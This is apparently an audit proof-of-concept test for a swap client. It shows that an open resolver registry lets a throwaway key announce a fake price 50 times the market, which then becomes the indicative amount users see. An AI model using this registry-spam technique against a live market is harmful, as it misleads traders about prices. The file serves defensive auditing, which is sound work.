// The registry is open (the shipped configs have no trusted list and allowUnlisted true), and an
// announcement costs one fresh EVM key and two signatures. The page's "You receive about" amount
// and "Resolvers online" count come from the best announced price of any entry. A key that never
// quotes announces a price 50 times the market: the form shows that amount, and nothing ties the
// firm quotes the user is then shown to it (each quote is bounded by its own resolver's price only).
// Thousands of such entries also cost the page one Schnorr and one ECDSA recovery each.
//
// Run: node --test audit3/client/poc-registry-spam-indicative.test.mjs
// This PoC asserts the bad behaviour; it fails once the fix is in place.
import { test } from "node:test";
import assert from "node:assert/strict";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";
import { createMarket } from "../../src/client/swap.mjs";
import { makeAnnounce } from "../../src/board/events.mjs";
import { newBoardKey, boardPublicKey } from "../../src/board/nostr.mjs";
import { NATIVE } from "../../src/evm.mjs";

test("one free key sets the indicative amount the form shows", async () => {
  const market = { iceGenesis: "cd".repeat(32), evmChainId: 1, escrow: "0x" + "2".repeat(40) };
  let deliver;
  const pool = { subscribe: (_f, cb) => ((deliver = cb), () => {}), query: async () => [], publish: async () => [] };
  const m = createMarket({ ice: { genesisHash: market.iceGenesis, hrp: "tice" }, evm: { chainId: 1, escrow: market.escrow }, resolvers: { trusted: [], allowUnlisted: true } }, { pool, evmPub: {}, ice: {} });
  const announce = async (pricePerRoot, name) => {
    const acct = privateKeyToAccount(generatePrivateKey());
    const boardSecret = newBoardKey();
    const ev = await makeAnnounce({ boardSecret, boardKey: boardPublicKey(boardSecret), signEvm: (t) => acct.signMessage({ message: t }), evm: acct.address, ice: `tice1${"q".repeat(58)}`, market, name,
      markets: [{ token: NATIVE, symbol: "ETH", decimals: 18, sell: { pricePerRoot: String(pricePerRoot), minRoot: "1", maxRoot: (10n ** 30n).toString() }, buy: null }] });
    await deliver(ev);
    return acct.address;
  };
  const honest = await announce(10n ** 14n, "honest resolver"); // 0.0001 ETH per ROOT
  const fake = await announce(5n * 10n ** 15n, "best price"); // 50x, never quotes
  const best = m.indicative("sell", NATIVE, 10n ** 21n);
  assert.equal(best.resolver.evm, fake, "the indicative price is the fake entry's");
  assert.equal(best.price, 5n * 10n ** 15n);
  assert.equal(m.resolvers().length, 2);
  console.log(`indicative for 1000 ROOT: ${Number((10n ** 21n * best.price) / 10n ** 18n) / 1e18} ETH from ${best.resolver.name}; the only real resolver (${honest.slice(0, 10)}…) quotes ${Number((10n ** 21n * 10n ** 14n) / 10n ** 18n) / 1e18} ETH`);
});
